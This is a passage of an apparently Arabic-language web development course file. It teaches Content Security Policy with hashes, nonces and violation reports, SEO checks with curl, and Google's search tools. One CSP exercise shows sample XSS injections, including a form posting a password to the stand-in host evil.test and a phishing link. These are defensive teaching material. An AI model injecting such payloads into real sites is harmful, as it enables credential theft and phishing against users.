- **Network ثم Override headers:** غيّر الـ CSP على جهازك وجرّب سياسة جديدة من غير ما تلمس السيرفر (درس «Overrides»).

## الخلاصة

- CSP بيمنع السكربتات المحقونة، والتمن: inline و [[onclick]] و [[eval]] بيتمنعوا.
- رسالة Console فيها الـ directive والـ hash الجاهز.
- الحل: انقل لملفات، أو hash لسكربت ثابت، أو nonce جديد مع كل رد (ومعاه [[self]] أو nonce على كل الملفات).
- ابدأ بـ Report-Only و [[report-uri]]، وبعدين enforce.
- نفس الـ header في nginx بـ [[add_header ... always]]، و Next.js بـ nonce في درس «CSP nonce».`,
          sol: R`[[script-src 'self']]: [[app.js]] بس اشتغل، و ٣ رسايل [[Executing inline script ... The action has been blocked.]] (لكل سكربت hash مختلف)، ورسالة [[inline event handler]] للزرار.

مع الـ hash: السكربت ده اشتغل والباقي لأ. بـ nonce بس: الـ inline اللي عليه nonce اشتغل و [[app.js]] **اتمنع** ([[Loading the script ... violates ... "script-src 'nonce-r4nd0m'"]])، و [[eval]] رمى [[Evaluating a string as JavaScript violates...]].

Report-Only: كله اشتغل والرسايل فيها [[The policy is report-only]]، و [[/csp-report]] استقبل ٦ تقارير JSON ([[script-src-elem]] و [[script-src-attr]] و [[script-src]] لـ eval). و [[default-src 'self'; img-src 'self']]: الصورة من [[cdn.test]] اتمنعت بـ [[Loading the image ... violates ... "img-src 'self'"]].`,
          flag: "script",
          practice: [
            { lvl: 'سريع', t: R`**مراجعة:** اكتب ٣ طرق تخلّي سكربت inline يشتغل مع CSP، وأنهي واحدة مينفعش تستخدمها وليه، والفرق بين [[Content-Security-Policy]] و [[-Report-Only]].`, done: R`الطرق: ملف، و hash، و nonce، و [[unsafe-inline]] ممنوعة لأنها بتسمح للمحقون كمان، و Report-Only بيكتب بس ومبيمنعش.`, sol: R`**٣ طرق تخلّي سكربت inline يشتغل:**

1. **ملف:** انقله لملف، وده الأحسن و [[script-src 'self']] بيسمح بيه.
2. **hash:** بصمة السكربت في السياسة، ومناسب لسكربت ثابت.
3. **nonce:** رقم عشوائي جديد مع كل طلب، في الـ header وفي الـ [[<script>]].

**الممنوعة:** [[unsafe-inline]]، لأنها بتسمح لأي سكربت inline، حتى اللي المهاجم حقنه، فكأنك شيلت CSP.

**الفرق:** [[Content-Security-Policy]] بيمنع ويكتب. و [[Content-Security-Policy-Report-Only]] بيكتب بس، والسكربت بيشتغل. يعني تجرّب السياسة من غير ما تكسر الموقع.

الغلطة: تحسب إن [[unsafe-inline]] مع [[nonce]] ضعف. لما nonce موجود، المتصفحات الحديثة بتتجاهل [[unsafe-inline]]. بس الاثنين معًا في سياسة بيلخبطوا القارئ.

المعمل في التمارين الجاية بيطبّق الـ ٣:

~~~text الناتج
ملف و hash و nonce. unsafe-inline ممنوعة. Report-Only بيكتب بس.
~~~` },
            { lvl: 'تطبيق', t: R`**اقرا رسالة:** خد أول رسالة CSP من قسم ١، وطلّع منها: إيه اللي اتمنع، والـ directive، والـ hash، وحط الـ hash في السياسة وجرّب.`, done: R`السكربت ده بقى شغّال، و Console فيه رسالتين بس (للسكربتين التانيين)، والـ hash اللي حسبته بـ [[openssl]] مطابق.`, sol: R`~~~bash
echo -n "document.body.dataset.boot='ok'" | openssl dgst -sha256 -binary | openssl base64
~~~
~~~text السياسة بعد التعديل
Content-Security-Policy: script-src 'self' 'sha256-zGiH9C4oJq+7evMPu/gfItAWocUyL9EP8dsJ7tDCutM='
~~~

الرسالة بتقول ٣ حاجات: **اللي اتمنع** ([[Executing inline script]])، و **الـ directive** ([[script-src 'self']])، و **الـ hash** جاهز في [[sha256-...]]. فـ Chrome بيحسبه لك.

و [[echo -n]] مهمة: السطر الجديد جزء من المحتوى، ومن غير [[-n]] الـ hash هيختلف. والمحتوى هو اللي بين [[<script>]] و [[$__lt/script>]] **بالظبط**، بأي مسافات.

الغلطة: تعدّل مسافة في السكربت، فالـ hash يبوظ والسكربت يقع. ولو الـ build بيصغّر السكربت، الـ hash لازم يتحسب بعد الـ build.

المعمل صفحة فيها ٣ سكربتات inline. واحد بس اتسمح له:

~~~text الناتج
قبل:  dataset = {}                  3 رسايل
بعد:  dataset = {"boot":"ok"}       2 رسايل (للسكربتين التانيين)
openssl: zGiH9C4oJq+7evMPu/gfItAWocUyL9EP8dsJ7tDCutM=   ← مطابق
~~~` },
            { lvl: 'تطبيق', t: R`**ابني:** سيرفر Node بيولّد nonce جديد مع كل طلب بـ [[crypto.randomBytes(16)]]، ويحطه في الـ header وفي كل [[<script>]] في الصفحة (inline وملفات).`, done: R`ريفريش مرتين: الـ nonce في Response Headers مختلف كل مرة، ومفيش ولا رسالة CSP، ولو حقنت [[<script>alert(1)</script>]] من غير nonce من Elements أو من parameter، مبيشتغلش ورسالته في Console.`, sol: R`~~~js nonce.mjs
import http from "node:http";
import crypto from "node:crypto";
http.createServer((req, res) => {
  const u = new URL(req.url, "http://x");
  if (u.pathname === "/app.js") {
    res.writeHead(200, { "Content-Type": "text/javascript" });
    return res.end('document.body.dataset.file = "ok"');
  }
  const n = crypto.randomBytes(16).toString("base64");
  const inj = u.searchParams.get("q") || "";            // محاكاة حقن
  res.writeHead(200, { "Content-Type": "text/html; charset=utf-8", "Content-Security-Policy": $__btscript-src 'nonce-$__{n}'$__bt });
  res.end($__bt<!doctype html><body><script nonce="$__{n}">document.body.dataset.inl = "ok"$__lt/script><script nonce="$__{n}" src="/app.js">$__lt/script>$__{inj}</body>$__bt);
}).listen(8973, "127.0.0.1");
~~~

[[crypto.randomBytes(16)]] بيطلّع رقم عشوائي من ١٦ بايت، و [[base64]] عشان يبقى نص. ولازم يتولّد **لكل طلب**، جوه الـ handler مش بره. لأن لو ثابت، المهاجم يقراه من أي رد ويحطه في سكربته.

والـ header والـ [[<script>]] لازم نفس القيمة. والسياسة [[nonce]] بس، من غير [[self]]، فملف [[/app.js]] كمان محتاج [[nonce]]، وده فخ الدرس.

المحقون مفيهوش nonce، فمبيشتغلش. والـ [[nonce]] مش ظاهر في Elements لأن المتصفح بيخبيه عن JavaScript.

الغلطة: تحط nonce في صفحة متكيّشة. كل الزوار هياخدوا نفس الرقم. والصفحات دي لازم [[no-store]] أو CDN بيولّده.

~~~text الناتج
ريفريش مرتين:
RzSCbwRUjmC91U1pyESBwg==
NzTZ3KvLHdsViCi7w2sBXg==
dataset = {"inl":"ok","file":"ok"}    ولا رسالة CSP

?q=<script>document.body.dataset.evil="1"$__lt/script>:
dataset = {"inl":"ok","file":"ok"}    (من غير evil)
Executing inline script violates the following Content Security Policy directive 'script-src 'nonce-...''
~~~` },
            { lvl: 'تطبيق', t: R`**صلّح:** صفحة فيها ٤ زراير [[onclick="..."]] وعليها [[script-src 'self']]. انقلهم لـ [[addEventListener]] في ملف، من غير [[unsafe-hashes]].`, done: R`مفيش رسايل [[inline event handler]] في Console، والزراير الـ ٤ شغالين، و [[grep -c "onclick=" index.html]] = [[0]].`, sol: R`~~~html قبل
<button onclick="a1()">1</button>
<button onclick="a2()">2</button>
<button onclick="a3()">3</button>
<button onclick="a4()">4</button>
<script src="/btn.js">$__lt/script>
~~~
~~~html بعد
<button data-act="a1">1</button>
<button data-act="a2">2</button>
<button data-act="a3">3</button>
<button data-act="a4">4</button>
<script src="/btn.js">$__lt/script>
~~~
~~~js btn.js
window.a1 = () => out.textContent = "a1";
window.a2 = () => out.textContent = "a2";
window.a3 = () => out.textContent = "a3";
window.a4 = () => out.textContent = "a4";
document.querySelectorAll("[data-act]").forEach(b => b.addEventListener("click", () => window[b.dataset.act]()));
~~~
~~~bash
grep -c "onclick=" index.html
~~~

[[onclick=]] كود جوه HTML، فهو inline، و [[script-src 'self']] بيمنعه، لأن المهاجم ممكن يحقن [[<img onerror=...>]] بنفس الطريقة. [[addEventListener]] في ملف مسموح.

و [[data-act]] بدل ما تكرر [[addEventListener]] ٤ مرات: كل زرار بيقول عايز إيه، وسطر واحد بيربط الكل.

الغلطة: تحط [[unsafe-hashes]] بدل ما تنقل الكود، أو تنسى إن السكربت لازم ييجي بعد الزراير، أو تستخدم [[defer]]. و [[window[...]]] هنا آمن لأن القيم من HTML بتاعك، وبس لو جاية من يوزر محتاج لستة مسموحة.

~~~text الناتج
قبل: الزرار مبيعملش حاجة
Executing inline event handler violates the following Content Security Policy directive 'script-src 'self''   (4 مرات)

بعد: a1  a2  a3  a4   ولا رسالة
grep -c "onclick=" index.html   0
~~~` },
            { lvl: 'تحدي', t: R`**ابني (تقارير):** endpoint [[/csp-report]] بيحفظ كل تقرير سطر JSON في ملف، وسكربت بيلخّص: كل [[violated-directive]] و [[blocked-uri]] وعددهم، متترتب. شغّل Report-Only على صفحاتك واجمع.`, done: R`الملخص فيه جدول (زي [[script-src-elem inline 3]] و [[img-src https://cdn... 12]])، وبعد ما صلّحت أكتر سطر وعملت ريفريش، عدده بقى صفر.`, sol: R`~~~js جوه السيرفر
if (url === "/csp-report") {
  let b = "";
  req.on("data", d => b += d);
  return req.on("end", () => {
    fs.appendFileSync("csp.ndjson", JSON.stringify(JSON.parse(b)["csp-report"]) + "\n");
    res.writeHead(204);
    res.end();
  });
}
~~~
~~~text الـ header
Content-Security-Policy-Report-Only: script-src 'self'; img-src 'self'; report-uri /csp-report
~~~
~~~js sum.cjs
const fs = require("fs");
const rows = {};
for (const l of fs.readFileSync("csp.ndjson", "utf8").trim().split("\n")) {
  if (!l) continue;
  const r = JSON.parse(l);
  const k = r["violated-directive"] + " " + r["blocked-uri"];
  rows[k] = (rows[k] || 0) + 1;
}
for (const [k, n] of Object.entries(rows).sort((a, b) => b[1] - a[1])) console.log(k, n);
~~~

كل تقرير JSON فيه [[csp-report]]، وسطر لكل تقرير (ndjson) أسهل من ملف واحد ضخم: [[appendFileSync]] بيزوّد سطر من غير ما يقرا الملف.

والمفتاح [[directive + blocked-uri]] بيجمع المتشابه، و [[sort]] بيجيب الأكتر الأول، وده اللي تصلّحه الأول. و [[inline]] معناها سكربت في الصفحة.

ده نفس طريق CSP الآمن: Report-Only ← اجمع أسبوع ← صلّح ← فعّله.

الغلطة: تعتمد على التقارير من غير حد: أي حد يقدر يبعت لـ [[/csp-report]]، فحط limit لحجم البودي وللـ rate. وextensions بتعمل مخالفات مش منك، فمتتفزعش من [[chrome-extension]].

جرّبنا: صفحة فيها سكربتين inline و ٣ صور خارجية، و ريفريش مرة، وبعد ما شيلنا السكربتين:

~~~text الناتج
قبل:
script-src-elem inline 4
img-src https://cdn.test/a.png?2 2
img-src https://cdn.test/a.png 2
img-src https://cdn.test/b.png 2

بعد ما صلّحنا الأول وريفريش مرة:
img-src https://cdn.test/b.png 1
img-src https://cdn.test/a.png 1
(script-src-elem inline بقى صفر)
~~~` },
            { lvl: 'تحدي', t: R`**اشرحها:** ليه CSP مش بديل عن escaping البيانات في الـ HTML؟ اكتب ٣ أمثلة لـ XSS أو حقن الـ CSP مش بيمنعهم أو بيقلل أثرهم بس (مثلًا [[<a href>]] لموقع تاني، أو [[<form action>]]، أو CSS).`, done: R`الأمثلة فيها حاجة زي لينك مزيف أو فورم بيبعت لموقع تاني (إلا لو [[form-action]])، أو تعديل نص الصفحة، وكاتب إن CSP طبقة تانية والأولى escaping والـ sanitizing.`, sol: R`~~~text إجابة نموذجية
CSP بيمنع تشغيل السكربت بعد ما الحقن حصل، بس الـ HTML المحقون نفسه لسه في الصفحة، فبيقلل الأثر، مش بيمنع الحقن.
مثال 1: <form action="https://evil.test/steal"> بيبعت الباسورد لموقع تاني، إلا لو فيه form-action.
مثال 2: <a href="https://evil.test/phish">جدد حسابك</a> لينك مزيف، CSP مش بيمنع التنقّل.
مثال 3: <style> أو نص مزيف زي «الموقع اتقفل»، بيغيّر الشكل والكلام، وسكربت مش محتاج.
~~~

الترتيب: **الطبقة الأولى** escaping لكل بيانات داخلة في HTML، و sanitizing لو لازم HTML. **الطبقة التانية** CSP، لما الأولى تفوت حاجة.

جرّبناها على صفحة بتطبع parameter من غير escaping، و [[script-src 'self']]: الفورم والحقن والـ CSS كلهم اشتغلوا.

الغلطة: تعتبر CSP سبب تسيب escaping. وخد بالك إن [[default-src]] مش بيغطي [[form-action]]، فلازم تكتبه صريح.

~~~text الناتج
script-src 'self':
فورم محقون:  سيرفر evil.test استلم POST /steal  password=hunter2
لينك محقون:  الصفحة راحت http://evil.test:8974/phish
نص و CSS:    <p> بقى rgb(255, 0, 0)، و h1 «الموقع اتقفل» ظاهر

default-src 'self'; form-action 'self':
Sending form data to 'http://evil.test:8974/steal' violates the following Content Security Policy directive: "form-action 'self'".
~~~` },
          ],
          ci: [
            { os: [R`ubuntu`, R`macos`, R`windows`], sh: R`node`, run: R`import crypto from "node:crypto";
import http from "node:http";
const inline = "document.body.dataset.boot='ok'";
const hash = crypto.createHash("sha256").update(inline).digest("base64");
console.log("hash:", hash);
console.log("matches Chrome:", hash === "zGiH9C4oJq+7evMPu/gfItAWocUyL9EP8dsJ7tDCutM=");
console.log("with newline:", crypto.createHash("sha256").update(inline + "\n").digest("base64") === hash);
const srv = http.createServer((req, res) => {
  const nonce = crypto.randomBytes(16).toString("base64");
  res.setHeader("content-security-policy", "script-src 'self' 'nonce-" + nonce + "'");
  res.end('<script nonce="' + nonce + '">' + inline + "</script>");
}).listen(0, "127.0.0.1", async () => {
  const url = "http://127.0.0.1:" + srv.address().port;
  const a = await fetch(url), b = await fetch(url);
  const n1 = a.headers.get("content-security-policy").match(/nonce-([^']+)/)[1];
  const n2 = b.headers.get("content-security-policy").match(/nonce-([^']+)/)[1];
  console.log("nonce in body:", (await a.text()).includes('nonce="' + n1 + '"'));
  console.log("new nonce each response:", n1 !== n2);
  srv.close();
});`, expect: [R`hash: zGiH9C4oJq+7evMPu/gfItAWocUyL9EP8dsJ7tDCutM=`, R`matches Chrome: true`, R`with newline: false`, R`nonce in body: true`, R`new nonce each response: true`] },
          ],
        },
        {
          cmd: "SEO من الترمنال",
          title: "اللي جوجل بيقراه",
          desc: "الـ title والـ description وصورة og اللي بتظهر لما حد يشير اللينك، و robots.txt اللي بيقول لجوجل يدخل فين، و sitemap. لو الأوامر دي طلعت فاضية وانت شايف الكلام في المتصفح، يبقى المحتوى بيترسم بـ JavaScript، وده اللي بيفرق فيه SSR.",
          example: R`curl -s https://example.com | grep -iE "<title|name=\"description\"|property=\"og:"
curl -s https://example.com/robots.txt
curl -sI https://example.com/sitemap.xml`,
          try: "شغّلهم على موقعك واتأكد إن كل صفحة ليها title و description مختلفين.",
          flag: "term",
          deep: {
            why: "جوجل بيقرا الـ HTML زي curl مش زي المتصفح. الـ title والـ description لازم يكونوا في الـ source.",
            how: R`[[curl -s]] بيجيب الـ source، و[[grep]] بيلاقي السطور المهمة. [[<title>]] في تاب المتصفح وفي نتايج جوجل. [[name="description"]] الوصف تحت العنوان. [[property="og:]] بيظهر لما حد يشارك الـ link.

لو الـ grep طلع فاضي، الـ content بيتعمل بـ JavaScript (CSR) وجوجل ممكن ما يقراهوش بسهولة. الحل SSR أو static generation.

[[robots.txt]] بيقول لـ crawlers إيه اللي يدخلوا فيه. [[sitemap.xml]] خريطة بكل صفحات الموقع.`,
            when: "بعد كل إصدار: اتأكد إن الـ meta tags صح. ولما حد بيشارك الموقع والصورة مش بتظهر.",
            mistakes: "تفتح الموقع في المتصفح وتشوف الـ title وتفتكر جوجل شايفه. استخدم curl للتأكيد دايمًا."
          },
          teach: R`## الأول: curl بيشوف زي الـ crawler

الـ crawler (برنامج جوجل أو واتساب اللي بيقرا الصفحات) بيبدأ بالـ HTML اللي السيرفر بعته، زي [[curl]]، مش زي متصفحك اللي بيشغّل JavaScript. فلو الكلام مش في ناتج curl، فيه احتمال كبير الـ bot ميشوفهوش. اتشغّل في [[docker run --rm ubuntu:24.04]] على example.com، وعلى سيرفر محلي فيه صفحة SSR وصفحة SPA.

---

## ١. السطر الأول

~~~bash
curl -s https://example.com | grep -iE "<title|name=\"description\"|property=\"og:"
~~~

| الحتة | معناها |
|---|---|
| [[curl -s URL]] | هات الـ HTML بسكوت |
| [[<title]] | عنوان الصفحة (التاب ونتايج جوجل) |
| [[name=\"description\"]] | الوصف تحت العنوان في جوجل. [[\"]] علامة تنصيص جوه النص |
| [[property=\"og:]] | Open Graph: العنوان والصورة لما حد يشارك اللينك |

~~~text الناتج على example.com
<!doctype html><html lang=en><head><meta charset=utf-8>...<title>Example Domain</title><style>...</style></head><body>...</body></html>
~~~

(اختصرت السطر.) الصفحة كلها سطر واحد، فـ grep طبعه كله عشان فيه [[<title]]. ومفيهوش description ولا og، يعني لو حد شارك اللينك هيظهر العنوان بس من غير وصف ولا صورة.

على صفحة SSR محلية:

~~~text الناتج
<html><head><meta charset="utf-8"><title>Shop</title>
<meta name="description" content="Fresh deals every day">
<meta property="og:title" content="Shop">
<meta property="og:image" content="https://example.com/og.png">
~~~

وعلى صفحة SPA بنفس المحتوى، اللي React بيحط الـ description فيها بعد التحميل: سطر [[<title>Shop</title>]] بس.

## ٢. [[curl -s https://example.com/robots.txt]]

robots.txt ملف نص في جذر الموقع بيقول لكل crawler يدخل فين. على example.com رجع **نفس صفحة الـ HTML**، ولما سألت عن الـ status:

~~~text curl -s -o /dev/null -w "%{http_code} %{content_type}"
404 text/html; charset=utf-8
~~~

يعني مفيش robots.txt، والسيرفر رجّع صفحة 404 بـ HTML. وده لازم تاخد بالك منه: [[curl -s]] مش بيقولك الـ status. ([[-o /dev/null]] ارمي البودي، و [[-w]] اطبع معلومات عن الرد.) على السيرفر المحلي:

~~~text الناتج
User-agent: *
Disallow: /admin/
Sitemap: http://127.0.0.1:8791/sitemap.xml
~~~

- [[User-agent: *]]: القواعد دي لكل الـ crawlers.
- [[Disallow: /admin/]]: متدخلش هنا. ([[Disallow: /]] لوحدها = متدخلش الموقع كله.)
- [[Sitemap:]]: مكان الـ sitemap.

## ٣. [[curl -sI https://example.com/sitemap.xml]]

~~~text الناتج على example.com
HTTP/2 404
~~~

~~~text الناتج على السيرفر المحلي
HTTP/1.1 200 OK
Content-Type: application/xml; charset=utf-8
~~~

[[-I]] هنا لأننا عايزين نعرف «موجود ولا لأ» بس، فالسطر الأول كفاية.

## الخلاصة

- اللي مش في [[curl -s]] ممكن جوجل والـ bots ميشوفوهوش بسهولة.
- كل صفحة: title و description مختلفين، و og:image للمشاركة.
- [[curl -s]] بيخبّي الـ status، فاسأل بـ [[-I]] أو [[-w "%{http_code}"]].`,
          lines: [
            "هات الصفحة زي ما جوجل بيشوفها، وطلّع الـ title والـ description و Open Graph. لو فاضي، المحتوى بيتعمل بـ JavaScript.",
            "ملف robots.txt: إيه اللي مسموح للـ crawlers.",
            "الـ sitemap موجود؟ (200 يعني موجود)."
          ],
          sol: R`على صفحة مظبوطة أمر الـ grep بيطلّع سطور فيها [[<title>...]] و [[<meta name="description" content="...">]] و [[<meta property="og:title" ...>]] و [[og:image]]. كرره على ٣ صفحات مختلفة (الرئيسية ومقال ومنتج) ولازم الـ title والـ description يختلفوا في كل واحدة.

الغلط الأشهر في SPA: كل الصفحات بترجّع نفس الـ title، أو grep مش بيلاقي description خالص لأن React بيحطها بعد التحميل. [[robots.txt]] المفروض يرجع نص فيه [[Sitemap: https://...]] ومفيهوش [[Disallow: /]] (دي بتمنع جوجل من الموقع كله، وبتتنسي من staging). و [[curl -sI .../sitemap.xml]] لازم يرجع [[200]]، لو [[404]] اعمل واحد.`,
          practice: [
            { lvl: 'سريع', t: R`**مراجعة:** شغّل السطور التلاتة على موقعك، واكتب: الـ title، والـ description، وصورة og، وفيه robots.txt ولا لأ، و sitemap بيرجّع كام.`, done: R`كل الخانات مكتوبة، وأي حاجة ناقصة متعلّم عليها، وعارف إن [[curl]] شايف اللي الـ crawler شايفه.`, sol: R`~~~bash
curl -s http://127.0.0.1:8975/ | grep -ioE "<title>[^<]*|<meta name=\"description\"[^>]*|<meta property=\"og:[^>]*"
curl -s http://127.0.0.1:8975/robots.txt
curl -sI http://127.0.0.1:8975/sitemap.xml | head -1
~~~

[[curl]] مبيشغّلش JavaScript، فهو بيشوف اللي crawlers كتير بتشوفه، زي معاينات الشات، وأول قراءة لجوجل. وعشان كده لو الـ title بيتحط بـ JavaScript، هيبقى فاضي هنا.

و [[-o]] مع [[grep]] بيطبع المطابق بس. مفيد لأن HTML متصغّر بيبقى سطر واحد ضخم، زي الدرس.

الغلطة: تحكم على SEO من Elements. وكمان [[robots.txt]] ممكن يرجّع [[200]] بصفحة HTML (SPA fallback)، فبص على المحتوى مش الكود. وصفحة 404 في [[sitemap.xml]] لازم تتحل.

~~~text الناتج
<title>مخبز السنبلة
<meta name="description" content="عيش طازة كل يوم"
<meta property="og:title" content="مخبز السنبلة"
<meta property="og:image" content="http://127.0.0.1:8975/og.png"

User-agent: *
Disallow: /admin
Sitemap: http://127.0.0.1:8975/sitemap.xml

HTTP/1.1 200 OK
~~~` },
            { lvl: 'تطبيق', t: R`**ابني:** سكربت بياخد لستة URLs ويطبع لكل واحد: الـ status، وطول الـ title، وفيه description ولا لأ، وفيه [[<link rel="canonical">]] ولا لأ، وفيه [[noindex]] ولا لأ.`, done: R`السكربت بيطبع جدول، وصفحة حطيت فيها [[<meta name="robots" content="noindex">]] ظهرت متعلّمة.`, sol: R`~~~bash seo.sh
#!/usr/bin/env bash
# usage: seo.sh url1 url2 ...
printf '%-36s %-4s %-5s %-5s %-5s %s\n' URL CODE TITLE DESC CANON NOINDEX
for u in "$@"; do
  code=$(curl -s -m 10 -o /tmp/seo.html -w '%{http_code}' "$u") || code=000
  t=$(grep -oiE '<title>[^<]*' /tmp/seo.html | sed 's/<[^>]*>//' | head -1)
  grep -qi 'name="description"' /tmp/seo.html && d=yes || d=no
  grep -qi 'rel="canonical"' /tmp/seo.html && c=yes || c=no
  grep -qiE 'name="robots"[^>]*noindex' /tmp/seo.html && n=NOINDEX || n=-
  printf '%-36s %-4s %-5s %-5s %-5s %s\n' "$u" "$code" "$__{#t}" "$d" "$c" "$n"
done
~~~
~~~bash
bash seo.sh http://127.0.0.1:8975/ http://127.0.0.1:8975/menu http://127.0.0.1:8975/old http://127.0.0.1:8975/gone
~~~

- [[-w '%{http_code}']] مع [[-o]]: الكود في متغير، والـ HTML في ملف، فبتفحصه كذا مرة من غير طلب تاني.
- [[printf '%-36s']]: عمود بعرض ثابت، فالجدول يبقى منظم.
- [[$__{#t}]]: طول النص.
- [[&& d=yes || d=no]]: اختصار [[if]]. مأمون هنا لأن الإسناد مش بيفشل.

**فخ العربي:** [[$__{#t}]] طلّع ٢٣ لـ [[مخبز السنبلة]] وهو ١٢ حرف، لأن Git Bash بيعدّ بايتات. شغّله بـ [[LC_ALL=C.UTF-8]] عشان يعدّ حروف. والسطر طويل لو الموقع عربي.

الغلطة: تدوّر على [[noindex]] في الصفحة بس. ممكن ييجي في header اسمه [[X-Robots-Tag]]، فزوّد [[curl -sI]] لو عايز تكمّل.

~~~text الناتج
URL                                  CODE TITLE DESC  CANON NOINDEX
http://127.0.0.1:8975/               200  23    yes   yes   -
http://127.0.0.1:8975/menu           200  12    no    yes   NOINDEX
http://127.0.0.1:8975/old            200  1     no    no    -
http://127.0.0.1:8975/gone           404  0     no    no    -
~~~` },
            { lvl: 'تحدي', t: R`**دوّر بنفسك:** نفس الصفحة بـ [[curl -A "Googlebot"]] وبـ [[curl -A "WhatsApp/2"]] وبـ [[curl]] عادي: الـ HTML متطابق؟ (بعض المواقع بترجّع حاجة مختلفة حسب الـ User-Agent).`, done: R`بـ [[diff]] بين التلات ردود: لو متطابقين كتبت كده، ولو لأ كتبت الفرق، وعارف إن رد مختلف لجوجل عن الناس اسمه cloaking وجوجل بيعاقب عليه.`, sol: R`~~~bash
curl -s http://127.0.0.1:8975/cloak > a.html
curl -s -A "Googlebot" http://127.0.0.1:8975/cloak > g.html
curl -s -A "WhatsApp/2" http://127.0.0.1:8975/cloak > w.html
diff a.html w.html && echo same-whatsapp
diff a.html g.html
~~~

[[-A]] بيغيّر الـ User-Agent، فالسيرفر فاكر إنك الـ bot ده. و [[diff]] بيقارن سطر بسطر، و [[<]] من الأول، و [[>]] من التاني، وفاضي مع exit [[0]] يعني متطابق.

المعمل سيرفر بيرجّع محتوى مختلف عمدًا لـ [[Googlebot]]. ده **cloaking**: محتوى مختلف للبوت عن الناس، وجوجل بيعاقب عليه، حسب وثائق Google Search. اختلاف عشان SSR مؤقت (dynamic rendering) ممكن يبقى مبرر بس لو نفس المحتوى.

الغلطة: تحسب أي اختلاف cloaking. صفحات كتير فيها وقت أو token بيتغيّر مع كل طلب. فكرر [[curl]] العادي مرتين الأول. وكمان Googlebot الحقيقي بييجي من IPs محددة، فالموقع ممكن يعاملك مختلف رغم الـ User-Agent.

~~~text الناتج
same-whatsapp
1c1
< <!doctype html><div id=root></div>
---
> <!doctype html><h1>مقال كامل للـ bot</h1>
~~~` },
          ],
        },
        {
          cmd: "أدوات جوجل",
          title: "إزاي جوجل شايف موقعك",
          desc: "ابحث في جوجل بـ [[site:example.com]] تعرف أنهي صفحات متسجلة عنده. Google Search Console (بعد ما تثبت إن الدومين بتاعك) هي أهم أداة: URL Inspection بيوريك الصفحة زي ما Googlebot شافها ولو فيها مشكلة. و Rich Results Test بيختبر الـ structured data (JSON-LD). و PageSpeed Insights للأداء.",
          example: R`site:example.com
site:example.com inurl:blog
search.google.com/search-console
search.google.com/test/rich-results
pagespeed.web.dev`,
          try: "سجّل موقع من مواقعك في Search Console، واعمل URL Inspection لصفحة جديدة.",
          flag: "keys",
          deep: {
            why: "جوجل هو أهم زائر لموقعك. محتاج تعرف إزاي هو شايفه، وإيه الصفحات اللي عنده.",
            how: R`[[site:example.com]] في Google Search بيعرض الصفحات اللي جوجل عنده. لو صفحة مهمة مش ظاهرة، جوجل مش وصل إليها أو فيها مشكلة.

Google Search Console: بتثبّت إنك صاحب الموقع، وبيوريك الـ impressions والـ clicks والـ position في نتايج البحث.

URL Inspection: بتحط URL وبيوريك Googlebot شايفه إيه. لو Googlebot مش قادر يشوف المحتوى (SPA من غير SSR) بيقولك.

Rich Results Test: لو فيه structured data (JSON-LD)، بيتحقق إنه صح وهيظهر كـ rich result.`,
            when: "بعد إطلاق الموقع. كل شهر تشوف اللي الناس بيبحثوا عنه. لما صفحة مهمة مش في جوجل.",
            mistakes: "تستنى جوجل يلاقي موقعك لوحده. ابعت sitemap في Search Console على طول."
          },
          teach: R`## الأول: الأدوات دي بتسأل جوجل نفسه

curl بيوريك اللي **ممكن** جوجل يشوفه، والأدوات دي بتوريك اللي جوجل **شافه فعلًا**. كلها مواقع على النت محتاجة حساب جوجل أو موقع حقيقي، فالشرح هنا من Google Search Central docs ومش متجرّب من الجهاز ده.

---

## ١. [[site:example.com]]

بتكتبه في خانة بحث جوجل العادية. [[site:]] معناها «النتايج من الدومين ده بس». النتايج = الصفحات اللي جوجل عامل لها index (فهرسة) تقريبًا. العدد اللي بيظهر تقريبي، فمتعتمدش عليه كرقم دقيق.

## ٢. [[site:example.com inurl:blog]]

[[inurl:blog]] = الـ URL فيه كلمة blog. الاتنين مع بعض: «صفحات الموقع ده اللي في قسم الـ blog». مفيد تشوف قسم معين اتفهرس ولا لأ.

## ٣. [[search.google.com/search-console]]

Google Search Console. لازم تثبت إن الموقع بتاعك:

| النوع | بيغطي | التأكيد |
|---|---|---|
| Domain | الدومين كله بكل الـ subdomains و http و https | TXT record في الـ DNS |
| URL prefix | الـ URL ده بس (مثلًا https://www) | ملف HTML أو meta tag أو Google Analytics |

وجواه: **URL Inspection** (حالة صفحة واحدة: متفهرسة؟ وآخر مرة Googlebot زارها؟ وشكلها زي ما شافها)، و **Performance** (الكلمات اللي ظهرت بيها، والظهور والضغطات)، و **Sitemaps** (تبعت الـ sitemap).

## ٤. [[search.google.com/test/rich-results]]

بيختبر الـ structured data: كود JSON-LD في الصفحة بيوصف المحتوى (منتج بسعر، مقال، أسئلة شائعة). لو صح، الصفحة ممكن تظهر في جوجل بشكل مميز (نجوم، سعر). بتديه URL أو كود.

## ٥. [[pagespeed.web.dev]]

PageSpeed Insights: بيشغّل Lighthouse من سيرفرات جوجل، **وفوقه** بيانات زوار حقيقيين من Chrome (CrUX) لو موقعك عليه زيارات كفاية. ده المكان اللي هتلاقي فيه INP الحقيقي، اللي Lighthouse لوحده مش بيقيسه.

| الأداة | بتجاوب على |
|---|---|
| [[site:]] | جوجل عنده إيه من موقعي؟ |
| Search Console | صفحة معينة متفهرسة؟ والناس بتلاقيني بإيه؟ |
| Rich Results Test | الـ structured data بتاعتي صح؟ |
| PageSpeed Insights | سرعتي في المعمل وعند الزوار الحقيقيين |

## الخلاصة

- [[site:]] نظرة سريعة، و Search Console هو المرجع الحقيقي.
- ابعت الـ sitemap في Search Console أول ما الموقع يطلع.
- PageSpeed Insights = Lighthouse + بيانات زوار حقيقيين.`,
          sol: R`في Search Console: Add property، واختار Domain (بيتأكد بـ TXT record في الـ DNS) أو URL prefix (بيتأكد بملف HTML أو meta tag). بعد التأكيد حط لينك الصفحة الجديدة في خانة البحث فوق (URL Inspection).

الغالب هتشوف [[URL is not on Google]] لصفحة جديدة، وده طبيعي. دوس Test Live URL عشان تتأكد إن جوجل قادر يوصلها (لازم يقول [[URL is available to Google]])، وبعدين Request Indexing. بعد أيام ارجع هتلاقيها [[URL is on Google]].

لو قالك [[Excluded by 'noindex' tag]] أو [[Blocked by robots.txt]] ده غلط عندك مش عند جوجل. وخد بالك إن البيانات في Performance بتاخد يومين تلاتة تظهر لموقع جديد.`,
          practice: [
